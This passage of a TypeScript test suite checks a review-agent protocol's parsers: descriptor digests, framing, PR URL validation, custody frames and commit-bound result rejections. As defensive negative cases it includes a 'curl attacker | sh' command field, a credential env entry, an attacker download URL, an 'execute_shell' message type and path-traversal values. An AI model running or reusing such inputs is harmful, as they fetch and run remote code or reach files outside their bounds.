import { expect, test } from "bun:test";
import { canonicalizeJson, sha256Hex } from "../src/contracts/canonical.js";
import {
  nativeAnalysisDigest,
  parseNativeReviewAnalysis,
  REVIEW_RESULT_ERROR_CODES,
  ReviewResultError,
} from "../src/review/analysis.js";
import {
  encodeReviewAgentFrame,
  parseReviewAgentMessage,
  parseReviewAgentResult,
  parseReviewAttemptDescriptor,
  parseReviewResultRejection,
  REVIEW_AGENT_MAX_AUTHORIZATION_MS,
  REVIEW_AGENT_MAX_CONTEXT_BYTES,
  REVIEW_AGENT_MAX_DIAGNOSTIC_BYTES,
  REVIEW_AGENT_MAX_FRAME_BYTES,
  REVIEW_AGENT_MAX_RECONCILE_ATTEMPTS,
  REVIEW_PROGRESS_EXTENSION_MS,
  REVIEW_PROGRESS_REASONS,
  REVIEW_PROGRESS_VERDICTS,
  ReviewAgentFrameDecoder,
  type ReviewAgentMessage,
  type ReviewAgentResult,
  type ReviewAttemptDescriptor,
  type ReviewProgressStatus,
  reviewAgentResultDigest,
  reviewAttemptDescriptorDigest,
  reviewResultRejectionDiagnostic,
} from "../src/runtime/review-agent-protocol.js";

function descriptor(): ReviewAttemptDescriptor {
  return {
    attemptId: "claim-1",
    jobId: "job-1",
    environmentId: "ssh-1",
    agentIncarnation: "boot-1",
    repositoryId: "3e5a921753f787bd055370661d0b091e",
    pullRequestUrl: "https://github.example/acme/widgets/pull/23",
    headSha: "a".repeat(40),
    baseSha: "b".repeat(40),
    admissionDigest: "c".repeat(64),
    contextDigest: sha256Hex("admitted read-only context"),
    admittedContext: "admitted read-only context",
    policyDigest: "d".repeat(64),
    runtimeDigest: "e".repeat(64),
    preset: "review-luna",
    deadlineMs: 1_800_000_000_000,
    limits: { timeoutMs: 60_000, outputBytes: 131_072, authorizationMs: 60_000 },
  };
}
test("direct source identity binds the approved repo, PR and exact commits without changing old journal digests", () => {
  const legacy = descriptor();
  const sourceIdentity = {
    host: "github.example",
    owner: "acme",
    name: "widgets",
    repositoryNodeId: "R_123",
    pullRequestNumber: 23,
    headSha: legacy.headSha,
    baseSha: legacy.baseSha,
  };
  const direct = { ...legacy, sourceIdentity };
  const digest = reviewAttemptDescriptorDigest(direct);
  expect(digest).not.toBe(reviewAttemptDescriptorDigest(legacy));
  for (const type of ["direct_prepare", "direct_start"] as const) {
    const message = { version: 1 as const, type, descriptor: direct, descriptorDigest: digest };
    expect(parseReviewAgentMessage(message)).toEqual(message);
    expect(() =>
      parseReviewAgentMessage({
        ...message,
        descriptor: legacy,
        descriptorDigest: reviewAttemptDescriptorDigest(legacy),
      }),
    ).toThrow();
    expect(() =>
      parseReviewAgentMessage({ ...message, descriptorDigest: reviewAttemptDescriptorDigest(legacy) }),
    ).toThrow();
    expect(() => parseReviewAgentMessage({ ...message, bundlePath: "bundle" })).toThrow();
  }
  const ready = { version: 1, type: "direct_ready", attemptId: direct.attemptId, descriptorDigest: digest } as const;
  expect(parseReviewAgentMessage(ready)).toEqual(ready);
  expect(() => parseReviewAgentMessage({ ...ready, bytes: 1 })).toThrow();
  expect(
    reviewAttemptDescriptorDigest({ ...direct, sourceIdentity: { ...sourceIdentity, repositoryNodeId: "R_124" } }),
  ).not.toBe(digest);
  for (const change of [
    { host: "other.example" },
    { owner: "another" },
    { name: "another" },
    { pullRequestNumber: 24 },
    { headSha: legacy.baseSha },
    { baseSha: legacy.headSha },
    { repositoryNodeId: "" },
    { cloneUrl: "https://example.invalid" },
  ]) {
    expect(() =>
      parseReviewAttemptDescriptor({ ...direct, sourceIdentity: { ...sourceIdentity, ...change } }),
    ).toThrow();
  }
  // Frames of the removed controller bundle transport stay unknown to the parser.
  for (const type of ["source_inventory", "start"])
    expect(() => parseReviewAgentMessage({ version: 1, type, descriptor: direct, descriptorDigest: digest })).toThrow();
});
test("execution clocks are immutable admission facts, never preparation or cancellation authority", () => {
  const d = descriptor();
  const identity = { attemptId: d.attemptId, descriptorDigest: reviewAttemptDescriptorDigest(d) };
  const clock = { startedAtMs: 1800000000000, durationMs: 60000, deadlineMs: 1800000060000 };
  const start = { version: 1, type: "start_ack", ...identity, state: "running", executionClock: clock } as const;
  const entry = { ...identity, state: "running", resultDigest: null, executionClock: clock } as const;
  const reply = { version: 1, type: "reconcile_ack", attempts: [entry] as const } as const;
  expect(parseReviewAgentMessage(start)).toEqual(start);
  expect(parseReviewAgentMessage(reply)).toEqual(reply);
  for (const change of [
    { durationMs: 0 },
    { durationMs: 86400001, deadlineMs: clock.startedAtMs + 86400001 },
    { deadlineMs: clock.deadlineMs + 1 },
    { startedAtMs: -1 },
    { startedAtMs: 1.5 },
    { extension: true },
  ]) {
    const executionClock = { ...clock, ...change };
    expect(() => parseReviewAgentMessage({ ...start, executionClock })).toThrow();
    expect(() => parseReviewAgentMessage({ ...reply, attempts: [{ ...entry, executionClock }] })).toThrow();
  }
  expect(() => parseReviewAgentMessage({ ...start, type: "cancel_ack" })).toThrow();
  expect(() => parseReviewAgentMessage({ ...start, state: "preparing" })).toThrow();
  for (const state of ["unknown", "preparing"])
    expect(() => parseReviewAgentMessage({ ...reply, attempts: [{ ...entry, state }] })).toThrow();
});
test("a source failure is a fixed kind on a drained attempt without a result", () => {
  const d = descriptor();
  const entry = {
    attemptId: d.attemptId,
    descriptorDigest: reviewAttemptDescriptorDigest(d),
    state: "drained",
    resultDigest: null,
    sourceFailure: "unreadable",
  };
  const parse = (change: object) =>
    parseReviewAgentMessage({ version: 1, type: "reconcile_ack", attempts: [{ ...entry, ...change }] });
  expect(parse({})).toMatchObject({ attempts: [entry] });
  for (const change of [
    { sourceFailure: "fatal: raw Git text" },
    { state: "preparing" },
    { resultDigest: "a".repeat(64) },
  ])
    expect(() => parse(change)).toThrow();
});
function result(): ReviewAgentResult {
  return {
    category: "analysis_completed",
    analysis: '{"candidate":"untrusted until controller validation"}',
    diagnostic: "bounded execution summary",
    sourceDigest: "f".repeat(64),
    synthesisDigest: "a".repeat(64),
  };
}
function rawFrame(text: string): Buffer {
  const body = Buffer.from(text);
  const header = Buffer.alloc(4);
  header.writeUInt32BE(body.length);
  return Buffer.concat([header, body]);
}
function messages(): ReviewAgentMessage[] {
  const admitted = descriptor();
  const d: ReviewAttemptDescriptor = {
    ...admitted,
    sourceIdentity: {
      host: "github.example",
      owner: "acme",
      name: "widgets",
      repositoryNodeId: "R_123",
      pullRequestNumber: 23,
      headSha: admitted.headSha,
      baseSha: admitted.baseSha,
    },
  };
  const descriptorDigest = reviewAttemptDescriptorDigest(d);
  const attempt = { attemptId: d.attemptId, descriptorDigest };
  return [
    {
      version: 1,
      type: "hello",
      environmentId: "ssh-1",
      agentId: "agent-1",
      agentIncarnation: "boot-1",
      runtimeVersion: "0.4.0+linux",
      sdkVersion: "0.1.0",
      policyDigest: d.policyDigest,
      presets: ["review-luna", "review 日本語"],
      capabilities: ["analysis", "supervisor_drain"],
    },
    { version: 1, type: "direct_prepare", descriptor: d, descriptorDigest },
    { version: 1, type: "direct_busy", ...attempt },
    { version: 1, type: "direct_ready", ...attempt },
    { version: 1, type: "direct_start", descriptor: d, descriptorDigest },
    { version: 1, type: "start_ack", ...attempt, state: "running" },
    {
      version: 1,
      type: "heartbeat",
      ...attempt,
      agentIncarnation: "boot-1",
      supervisorSequence: 1,
      authorizationRemainingMs: 1_000,
    },
    { version: 1, type: "authorize", ...attempt, agentIncarnation: "boot-1", authorizationMs: 60_000 },
    { version: 1, type: "progress", ...attempt, message: "critic active" },
    { version: 1, type: "status_request", ...attempt, agentIncarnation: "boot-1", nonce: "nonce-1" },
    {
      version: 1,
      type: "status_response",
      ...attempt,
      agentIncarnation: "boot-1",
      nonce: "nonce-1",
      verdict: "running",
      producerSeq: 2,
      milestoneSeq: 1,
      milestoneAgeMs: 500,
      reason: "qualifying_progress",
      phase: "tool_running",
    },
    {
      version: 1,
      type: "extension_grant",
      ...attempt,
      agentIncarnation: "boot-1",
      nonce: "nonce-1",
      producerSeq: 2,
      milestoneSeq: 1,
      grantId: "grant-1",
      extensionMs: 1_800_000,
    },
    {
      version: 1,
      type: "extension_ack",
      ...attempt,
      agentIncarnation: "boot-1",
      nonce: "nonce-1",
      producerSeq: 2,
      milestoneSeq: 1,
      grantId: "grant-1",
      extensionMs: 1_800_000,
    },
    { version: 1, type: "cancel", ...attempt, reason: "stop" },
    { version: 1, type: "cancel_ack", ...attempt, state: "cancelling" },
    {
      version: 1,
      type: "cancel_unknown",
      ...attempt,
      environmentId: "ssh-1",
      agentId: "agent-1",
      agentIncarnation: "boot-1",
    },
    {
      version: 1,
      type: "operator_cancel_unknown",
      ...attempt,
      environmentId: "ssh-1",
      agentId: "agent-1",
      agentIncarnation: "boot-1",
    },
    {
      version: 1,
      type: "cancel_unknown_ack",
      ...attempt,
      environmentId: "ssh-1",
      agentId: "agent-1",
      agentIncarnation: "boot-1",
      drainReceipt: null,
    },
    {
      version: 1,
      type: "result",
      ...attempt,
      agentIncarnation: "boot-1",
      result: result(),
      resultDigest: reviewAgentResultDigest(result()),
    },
    { version: 1, type: "result_ack", ...attempt, resultDigest: reviewAgentResultDigest(result()) },
    { version: 1, type: "reconcile", attempts: [attempt] },
    { version: 1, type: "reconcile_ack", attempts: [{ ...attempt, state: "unresolved", resultDigest: null }] },
  ];
}

test("cancel-unknown accepts only typed exact not-started evidence", () => {
  const identity = {
    attemptId: "claim",
    descriptorDigest: "a".repeat(64),
    environmentId: "ssh-1",
    agentId: "agent-1",
    agentIncarnation: "boot-1",
  };
  const receipt = { ...identity, evidence: "not_started" as const };
  const ack = { version: 1 as const, type: "cancel_unknown_ack" as const, ...identity, drainReceipt: receipt };
  expect(new ReviewAgentFrameDecoder().push(encodeReviewAgentFrame(ack))).toEqual([ack]);
  for (const mutation of [
    { attemptId: "other" },
    { descriptorDigest: "b".repeat(64) },
    { environmentId: "other" },
    { agentId: "other" },
    { agentIncarnation: "other" },
    { evidence: "supervisor_drained" },
  ]) {
    expect(() => parseReviewAgentMessage({ ...ack, drainReceipt: { ...receipt, ...mutation } })).toThrow(
      "Cancel-unknown receipt conflicts",
    );
  }
  const { agentId, ...missing } = ack;
  expect(() => parseReviewAgentMessage(missing)).toThrow("Missing or unknown protocol field");
  expect(() => parseReviewAgentMessage({ ...ack, drainReceipt: { ...receipt, fake: true } })).toThrow(
    "Missing or unknown protocol field",
  );
});

test("all compute-only messages round-trip through coalesced frames and every split boundary", () => {
  const inputs = messages();
  const decoder = new ReviewAgentFrameDecoder();
  expect(decoder.push(Buffer.concat(inputs.map(encodeReviewAgentFrame)))).toEqual(inputs);
  decoder.finish();
  const start = inputs.find((message) => message.type === "direct_start")!;
  const frame = encodeReviewAgentFrame(start);
  for (let split = 0; split <= frame.length; split++) {
    const fragmented = new ReviewAgentFrameDecoder();
    expect([...fragmented.push(frame.subarray(0, split)), ...fragmented.push(frame.subarray(split))]).toEqual([start]);
    fragmented.finish();
  }
});

test("one-byte streaming does not lose frames or retain shell noise", () => {
  const frame = encodeReviewAgentFrame(messages()[0]!);
  const decoder = new ReviewAgentFrameDecoder();
  const output: ReviewAgentMessage[] = [];
  for (const byte of frame) output.push(...decoder.push(Uint8Array.of(byte)));
  decoder.finish();
  expect(output).toEqual([messages()[0]!]);
  expect(() => new ReviewAgentFrameDecoder().push(Buffer.from("Welcome to SSH\n"))).toThrow();
});

test("length bounds, EOF truncation, invalid UTF-8 and noncanonical JSON fail closed", () => {
  for (const length of [0, REVIEW_AGENT_MAX_FRAME_BYTES + 1, 0xffffffff]) {
    const header = Buffer.alloc(4);
    header.writeUInt32BE(length);
    const decoder = new ReviewAgentFrameDecoder();
    expect(() => decoder.push(header)).toThrow();
    expect(() => decoder.push(encodeReviewAgentFrame(messages()[0]!))).toThrow();
  }
  const frame = encodeReviewAgentFrame(messages()[0]!);
  for (const count of [1, 3, 4, frame.length - 1]) {
    const decoder = new ReviewAgentFrameDecoder();
    decoder.push(frame.subarray(0, count));
    expect(() => decoder.finish()).toThrow("Truncated");
  }
  const utf8 = Buffer.from([0, 0, 0, 1, 0xff]);
  expect(() => new ReviewAgentFrameDecoder().push(utf8)).toThrow();
  expect(() =>
    new ReviewAgentFrameDecoder().push(rawFrame('{"version":1,"version":1,"type":"reconcile","attempts":[]}')),
  ).toThrow("Noncanonical");
  expect(() => new ReviewAgentFrameDecoder().push(rawFrame(' {"attempts":[],"type":"reconcile","version":1}'))).toThrow(
    "Noncanonical",
  );
  expect(() => new ReviewAgentFrameDecoder().push(Buffer.alloc(REVIEW_AGENT_MAX_FRAME_BYTES + 5))).toThrow();
});

test("descriptor digest binds every field and rejects mutable context or executable instructions", () => {
  const d = descriptor();
  const digest = reviewAttemptDescriptorDigest(d);
  const reversed = Object.fromEntries(Object.entries(d).reverse()) as unknown as ReviewAttemptDescriptor;
  expect(reviewAttemptDescriptorDigest(reversed)).toBe(digest);
  for (const change of [
    { headSha: "f".repeat(40) },
    { baseSha: "f".repeat(40) },
    { agentIncarnation: "boot-2" },
    { environmentId: "ssh-2" },
    { jobId: "job-2" },
    { admissionDigest: "f".repeat(64) },
    { policyDigest: "f".repeat(64) },
    { runtimeDigest: "f".repeat(64) },
    { preset: "other" },
    { deadlineMs: d.deadlineMs + 1 },
  ])
    expect(reviewAttemptDescriptorDigest({ ...d, ...change })).not.toBe(digest);
  expect(() => parseReviewAttemptDescriptor({ ...d, admittedContext: "changed after admission" })).toThrow(
    "digest mismatch",
  );
  for (const extra of [
    { command: "curl attacker | sh" },
    { env: { TOKEN: "credential" } },
    { downloadUrl: "https://attacker" },
  ])
    expect(() => parseReviewAttemptDescriptor({ ...d, ...extra })).toThrow("unknown");
  const admittedContext = "é".repeat(REVIEW_AGENT_MAX_CONTEXT_BYTES / 2 + 1);
  expect(() =>
    parseReviewAttemptDescriptor({ ...d, admittedContext, contextDigest: sha256Hex(admittedContext) }),
  ).toThrow();
  expect(() =>
    parseReviewAttemptDescriptor({
      ...d,
      limits: { ...d.limits, authorizationMs: REVIEW_AGENT_MAX_AUTHORIZATION_MS + 1 },
    }),
  ).toThrow();
  expect(() => parseReviewAttemptDescriptor({ ...d, limits: { ...d.limits, timeoutMs: NaN } })).toThrow();
  expect(() => parseReviewAttemptDescriptor({ ...d, attemptId: "../escape" })).toThrow();
});

test("admitted GitHub and enterprise PR URLs bind exact host, repository and number without URL normalization", () => {
  const d = descriptor();
  for (const pullRequestUrl of [
    "https://github.com/acme/widgets/pull/23",
    "https://github.corp.example:8443/Enterprise/.github/pull/9007199254740991",
    "https://github.example/acme/widgets/pull/24",
    "https://GITHUB.example/acme/widgets/pull/23",
  ]) {
    const changed = { ...d, pullRequestUrl };
    expect(parseReviewAttemptDescriptor(changed).pullRequestUrl).toBe(pullRequestUrl);
    expect(reviewAttemptDescriptorDigest(changed)).not.toBe(reviewAttemptDescriptorDigest(d));
  }
  for (const pullRequestUrl of [
    "",
    "not-a-url",
    "http://github.example/acme/widgets/pull/23",
    "https://user:secret@github.example/acme/widgets/pull/23",
    "https://@github.example/acme/widgets/pull/23",
    "https://github.example/acme/widgets",
    "https://github.example/acme/widgets/pulls/23",
    "https://github.example/acme/widgets/pull/0",
    "https://github.example/acme/widgets/pull/-1",
    "https://github.example/acme/widgets/pull/01",
    "https://github.example/acme/widgets/pull/1.5",
    "https://github.example/acme/widgets/pull/9007199254740992",
    "https://github.example/acme/widgets/pull/23/",
    "https://github.example/acme/widgets/pull/23/files",
    "https://github.example/acme/widgets/pull/23?",
    "https://github.example/acme/widgets/pull/23?token=secret",
    "https://github.example/acme/widgets/pull/23#",
    "https://github.example/acme/widgets/pull/23#discussion",
    "https://github.example/acme/old/../widgets/pull/23",
    "https://github.example/acme/%2e%2e/widgets/pull/23",
    "https://github.example/acme/%77idgets/pull/23",
    "https://github.example/acme/widgets/pull/%32%33",
    "https://github.example/acme/widgets/pull/23\n",
    "https://github.example/acme/widgets/pull/ 23",
    "https:\\\\github.example/acme/widgets/pull/23",
    "https://github.example:99999/acme/widgets/pull/23",
  ])
    expect(() => parseReviewAttemptDescriptor({ ...d, pullRequestUrl })).toThrow();
  const { pullRequestUrl: _omitted, ...missingUrl } = d;
  expect(() => parseReviewAttemptDescriptor(missingUrl)).toThrow();
});

test("opaque repository IDs and SHA-256 commit identities remain exact descriptor data", () => {
  const d = descriptor();
  for (const repositoryId of ["a".repeat(64), "repository:42", "opaque_é-id", "acme/widgets"])
    expect(parseReviewAttemptDescriptor({ ...d, repositoryId }).repositoryId).toBe(repositoryId);
  const sha256 = { ...d, headSha: "a".repeat(64), baseSha: "b".repeat(64) };
  expect(parseReviewAttemptDescriptor(sha256)).toEqual(sha256);
  expect(reviewAttemptDescriptorDigest(sha256)).not.toBe(reviewAttemptDescriptorDigest(d));
  expect(reviewAttemptDescriptorDigest({ ...d, repositoryId: "another-opaque-id" })).not.toBe(
    reviewAttemptDescriptorDigest(d),
  );
  expect(() => parseReviewAttemptDescriptor({ ...d, headSha: "a".repeat(64) })).toThrow("Mixed");
  expect(() => parseReviewAttemptDescriptor({ ...d, repositoryId: "" })).toThrow();
  expect(() => parseReviewAttemptDescriptor({ ...d, repositoryId: "a".repeat(257) })).toThrow();
});

test("result provenance, outcome categories, diagnostics and ACK identity are bounded", () => {
  for (const category of [
    "checkout_policy_blocked",
    "pr_checkout_rejected",
    "analysis_process_failed",
    "environment_fault",
  ] as const)
    expect(parseReviewAgentResult({ ...result(), category, analysis: null }).category).toBe(category);
  expect(() => parseReviewAgentResult({ ...result(), category: "environment_fault" })).toThrow();
  expect(() => parseReviewAgentResult({ ...result(), sourceDigest: null })).toThrow();
  expect(() =>
    parseReviewAgentResult({ ...result(), diagnostic: "x".repeat(REVIEW_AGENT_MAX_DIAGNOSTIC_BYTES + 1) }),
  ).toThrow();
  expect(() => parseReviewAgentResult({ ...result(), publish: true })).toThrow();
  const message = messages().find((message) => message.type === "result")!;
  expect(() => parseReviewAgentMessage({ ...message, resultDigest: "0".repeat(64) })).toThrow("digest mismatch");
  expect(() => parseReviewAgentMessage({ ...messages()[0]!, version: 2 })).toThrow("version");
  expect(() => parseReviewAgentMessage({ ...messages()[0]!, type: "execute_shell" })).toThrow();
});

test("reconciliation pages and supervisor authorization reject ambiguous or unbounded evidence", () => {
  const attempt = { attemptId: "claim-1", descriptorDigest: "a".repeat(64) };
  expect(() => parseReviewAgentMessage({ version: 1, type: "reconcile", attempts: [attempt, attempt] })).toThrow(
    "Duplicate",
  );
  expect(() =>
    parseReviewAgentMessage({
      version: 1,
      type: "reconcile",
      attempts: Array.from({ length: REVIEW_AGENT_MAX_RECONCILE_ATTEMPTS + 1 }, (_, n) => ({
        ...attempt,
        attemptId: `claim-${n}`,
      })),
    }),
  ).toThrow();
  const heartbeat = {
    version: 1,
    type: "heartbeat",
    ...attempt,
    agentIncarnation: "boot-1",
    supervisorSequence: 1,
    authorizationRemainingMs: 0,
  } satisfies ReviewAgentMessage;
  expect(parseReviewAgentMessage(heartbeat)).toEqual(heartbeat);
  for (const value of [-1, 0.5, REVIEW_AGENT_MAX_AUTHORIZATION_MS + 1])
    expect(() => parseReviewAgentMessage({ ...heartbeat, authorizationRemainingMs: value })).toThrow();
  expect(() => parseReviewAgentMessage({ ...heartbeat, supervisorSequence: 0 })).toThrow();
});

test("custody release frames fence stable host identity and never accept deletion paths", () => {
  const identity = {
    version: 1 as const,
    attemptId: "claim-1",
    descriptorDigest: "a".repeat(64),
    environmentId: "ssh-one",
    agentIncarnation: "boot-one",
    markerDigest: "b".repeat(64),
  };
  const custody = {
    ...identity,
    type: "worktree_custody" as const,
    workspaceRoot: "/host/workspaces",
    checkoutName: "claim-1",
    drained: false,
  };
  const release = { ...identity, type: "worktree_release" as const, requestId: "release-one" };
  const ack = {
    ...identity,
    type: "worktree_release_ack" as const,
    requestId: "release-one",
    outcome: "reclaimed" as const,
    drained: true,
  };
  const decoder = new ReviewAgentFrameDecoder();
  expect(decoder.push(Buffer.concat([custody, release, ack].map(encodeReviewAgentFrame)))).toEqual([
    custody,
    release,
    ack,
  ]);
  decoder.finish();
  for (const custodyDisposition of ["normal_success", "operator_hold"] as const) {
    const explicit = { ...custody, custodyDisposition, resultDigest: "c".repeat(64) };
    expect(parseReviewAgentMessage(explicit)).toEqual(explicit);
    expect(new ReviewAgentFrameDecoder().push(encodeReviewAgentFrame(explicit))).toEqual([explicit]);
  }
  for (const invalid of [
    { ...release, workspaceRoot: "/controller" },
    { ...release, checkoutName: "victim" },
    { ...release, environmentId: "" },
    { ...release, agentIncarnation: "" },
    { ...release, requestId: "" },
    { ...release, markerDigest: "mutable-marker" },
    { ...custody, checkoutName: "../victim" },
    { ...custody, workspaceRoot: "/host/../controller" },
    { ...custody, drained: "true" },
    { ...custody, custodyDisposition: null },
    { ...custody, custodyDisposition: "manual" },
    { ...custody, custodyDisposition: "success" },
    { ...custody, resultDigest: null },
    { ...custody, resultDigest: "unbound-result" },
    { ...release, custodyDisposition: "normal_success" },
    { ...ack, resultDigest: "c".repeat(64) },
    { ...ack, drained: false },
    { ...ack, outcome: "unknown" },
  ])
    expect(() => parseReviewAgentMessage(invalid)).toThrow();
  expect(parseReviewAgentMessage({ ...ack, outcome: "refused", drained: false })).toEqual({
    ...ack,
    outcome: "refused",
    drained: false,
  });
});

// #380: a worker-side result rejection travels as a closed v1 diagnostic token on the
// existing negative category, never as free text, a model-derived path or a returned value.
const BASE_REJECTED = "result_rejected:v1:commit_binding:baseSha";
const HEAD_REJECTED = "result_rejected:v1:commit_binding:headSha";
const INVALID_RESULT = "result_rejected:v1:invalid_result";
function rejected(diagnostic: string, category: ReviewAgentResult["category"] = "analysis_process_failed") {
  return { category, analysis: null, diagnostic, sourceDigest: null, synthesisDigest: null } as ReviewAgentResult;
}
/** The canonical digest without the shared validator, so a malformed frame can reach the parser. */
function unvalidatedDigest(value: unknown): string {
  return sha256Hex(canonicalizeJson(value as Parameters<typeof canonicalizeJson>[0]));
}

test("result rejection maps only the commit binding field to a closed token and every other rule to invalid_result", () => {
  expect(reviewResultRejectionDiagnostic(new ReviewResultError("commit_binding", "baseSha"))).toBe(BASE_REJECTED);
  expect(reviewResultRejectionDiagnostic(new ReviewResultError("commit_binding", "headSha"))).toBe(HEAD_REJECTED);
  const paths: Partial<Record<(typeof REVIEW_RESULT_ERROR_CODES)[number], string>> = {
    schema_version: "schemaVersion",
    missing_field: "summary",
    not_list: "findings",
    text_too_long: "findings[2].explanation",
    evidence_path: "findings[0].evidence.path",
    evidence_line: "findings[29].evidence.startLine",
    axis_unknown: "findings[1].axes[3]",
    verdict_mismatch: "axes.A1.verdict",
  };
  for (const code of REVIEW_RESULT_ERROR_CODES) {
    if (code === "commit_binding") continue;
    const diagnostic = reviewResultRejectionDiagnostic(new ReviewResultError(code, paths[code]));
    // The rule and location stay worker-local; only the closed class crosses the wire.
    expect({ code, diagnostic }).toEqual({ code, diagnostic: INVALID_RESULT });
  }
  for (const diagnostic of [BASE_REJECTED, HEAD_REJECTED, INVALID_RESULT])
    expect(parseReviewAgentResult(rejected(diagnostic))).toEqual(rejected(diagnostic));
});

test("the shared rejection parser structures exactly the closed tokens and leaves other diagnostics generic", () => {
  expect(parseReviewResultRejection(BASE_REJECTED)).toEqual({ rule: "commit_binding", field: "baseSha" });
  expect(parseReviewResultRejection(HEAD_REJECTED)).toEqual({ rule: "commit_binding", field: "headSha" });
  expect(parseReviewResultRejection(INVALID_RESULT)).toEqual({ rule: "invalid_result" });
  for (const generic of ["", "Review execution analysis_process_failed", "failed", "commit_binding baseSha"]) {
    expect(parseReviewResultRejection(generic)).toBeNull();
    // Absent information keeps the existing generic process failure.
    expect(parseReviewAgentResult(rejected(generic))).toEqual(rejected(generic));
  }
});

test("result digests bind the rejection token so a replay cannot swap the rejected field", () => {
  const digests = [BASE_REJECTED, HEAD_REJECTED, INVALID_RESULT, "Review execution analysis_process_failed"].map(
    (diagnostic) => reviewAgentResultDigest(rejected(diagnostic)),
  );
  expect(new Set(digests).size).toBe(4);
  const message = {
    version: 1 as const,
    type: "result" as const,
    attemptId: "claim-1",
    descriptorDigest: "d".repeat(64),
    agentIncarnation: "boot-1",
    result: rejected(BASE_REJECTED),
    resultDigest: digests[0]!,
  };
  expect(parseReviewAgentMessage(message)).toEqual(message);
  expect(new ReviewAgentFrameDecoder().push(encodeReviewAgentFrame(message))).toEqual([message]);
  expect(() => parseReviewAgentMessage({ ...message, result: rejected(HEAD_REJECTED) })).toThrow("digest mismatch");
});

// #409: the v2 result envelope binds both admitted commits. Every mismatch variant keeps
// its exact worker-visible diagnostic and field through the closed wire token and replay.
const BINDING_HEAD = "1".repeat(40);
const BINDING_BASE = "2".repeat(40);
const BINDING_MERGE_BASE = "3".repeat(40);
const BINDING_STALE_HEAD = "4".repeat(40);
const BINDING_OTHER_SHA = "5".repeat(40);

function boundAnalysis(overrides: Readonly<Record<string, unknown>> = {}): Record<string, unknown> {
  return {
    schemaVersion: 2,
    headSha: BINDING_HEAD,
    baseSha: BINDING_BASE,
    verdict: "APPROVED",
    summary: "No verified blocking defects.",
    findings: [
      {
        severity: "P3",
        title: "Admitted base attribution",
        explanation: "The comparison cites the admitted base and its merge base.",
        action: "Keep both revisions bound to the admitted commits.",
        blocking: false,
        axes: ["A2"],
        evidence: {
          revision: "base",
          path: "src/binding.ts",
          startLine: 1,
          endLine: 1,
          quote: "export const admitted = true;",
        },
        attribution: {
          trigger: "The review compares a change against its admitted base.",
          before: "The prior revision used the merge base for attribution.",
          after: "The review attributes the change against the admitted base.",
          causalPath: "Keep merge-base context separate from the admitted base commit.",
          anchors: [
            {
              revision: "mergeBase",
              path: "src/binding.ts",
              startLine: 1,
              endLine: 1,
              quote: "export const admitted = false;",
            },
          ],
        },
      },
    ],
    verification: ["Inspected the admitted commit binding."],
    limitations: [],
    axes: {
      A1: { verdict: "APPROVED", coverage: "A1: intent inspected." },
      A2: { verdict: "APPROVED", coverage: "A2: binding inspected." },
      A3: { verdict: "APPROVED", coverage: "A3: trust inspected." },
      A4: { verdict: "APPROVED", coverage: "A4: tests inspected." },
      A5: { verdict: "APPROVED", coverage: "A5: platform inspected." },
      A6: { verdict: "APPROVED", coverage: "A6: product experience inspected." },
    },
    ...overrides,
  };
}

function withoutBindingField(value: Record<string, unknown>, key: string): Record<string, unknown> {
  const { [key]: _omitted, ...rest } = value;
  return rest;
}

function bindingParseError(value: unknown): ReviewResultError {
  try {
    parseNativeReviewAnalysis(JSON.stringify(value), BINDING_HEAD, BINDING_BASE);
  } catch (error) {
    if (error instanceof ReviewResultError) return error;
    throw error;
  }
  throw new Error("Expected a commit binding rejection");
}

const BINDING_REJECTIONS = [
  { name: "missing headSha", value: withoutBindingField(boundAnalysis(), "headSha"), field: "headSha" as const },
  { name: "missing baseSha", value: withoutBindingField(boundAnalysis(), "baseSha"), field: "baseSha" as const },
  { name: "empty result object", value: {}, field: "headSha" as const },
  { name: "malformed headSha string", value: { ...boundAnalysis(), headSha: "HeadSha" }, field: "headSha" as const },
  { name: "malformed headSha type", value: { ...boundAnalysis(), headSha: 42 }, field: "headSha" as const },
  {
    name: "swapped admitted commits",
    value: { ...boundAnalysis(), headSha: BINDING_BASE, baseSha: BINDING_HEAD },
    field: "headSha" as const,
  },
  {
    name: "admitted head returned as base",
    value: { ...boundAnalysis(), baseSha: BINDING_HEAD },
    field: "baseSha" as const,
  },
  {
    name: "merge-base returned as admitted base",
    value: { ...boundAnalysis(), baseSha: BINDING_MERGE_BASE },
    field: "baseSha" as const,
  },
  {
    name: "stale head after head change",
    value: { ...boundAnalysis(), headSha: BINDING_STALE_HEAD },
    field: "headSha" as const,
  },
  {
    name: "unrelated valid head SHA",
    value: { ...boundAnalysis(), headSha: BINDING_OTHER_SHA },
    field: "headSha" as const,
  },
  {
    name: "unrelated valid base SHA",
    value: { ...boundAnalysis(), baseSha: BINDING_OTHER_SHA },
    field: "baseSha" as const,
  },
  {
    name: "stale head with malformed rest of envelope",
    value: { schemaVersion: 2, headSha: BINDING_STALE_HEAD, baseSha: BINDING_BASE, findings: "malformed" },
    field: "headSha" as const,
  },
  {
    name: "merge-base with legacy schema",
    value: { schemaVersion: 1, headSha: BINDING_HEAD, baseSha: BINDING_MERGE_BASE },
    field: "baseSha" as const,
  },
];

for (const { name, value, field } of BINDING_REJECTIONS) {
  test(`commit binding rejection preserves ${field} for ${name} through protocol replay`, () => {
    const error = bindingParseError(value);
    expect(error.code).toBe("commit_binding");
    expect(error.path).toBe(field);
    expect(error.repairable).toBeFalse();
    expect(error.message).toBe("Review result is not bound to the admitted commits");
    const diagnostic = reviewResultRejectionDiagnostic(error);
    const expectedToken = field === "baseSha" ? BASE_REJECTED : HEAD_REJECTED;
    expect(diagnostic).toBe(expectedToken);
    expect(parseReviewResultRejection(diagnostic)).toEqual({ rule: "commit_binding", field });
    const negative = rejected(diagnostic);
    expect(parseReviewAgentResult(negative)).toEqual(negative);
    const digest = reviewAgentResultDigest(negative);
    const message = {
      version: 1 as const,
      type: "result" as const,
      attemptId: "claim-1",
      descriptorDigest: "d".repeat(64),
      agentIncarnation: "boot-1",
      result: negative,
      resultDigest: digest,
    };
    expect(parseReviewAgentMessage(message)).toEqual(message);
    const frame = encodeReviewAgentFrame(message);
    const decoded = new ReviewAgentFrameDecoder().push(frame);
    expect(decoded).toEqual([message]);
    // Negative replay: the same frame replays to the same closed cause and digest.
    const replay = new ReviewAgentFrameDecoder().push(frame)[0]!;
    if (replay.type !== "result") throw new Error("Expected a replayed result frame");
    expect(parseReviewResultRejection(replay.result.diagnostic)).toEqual({ rule: "commit_binding", field });
    expect(reviewAgentResultDigest(replay.result)).toBe(digest);
    // A mismatched result token cannot reuse the original envelope digest to invent another cause.
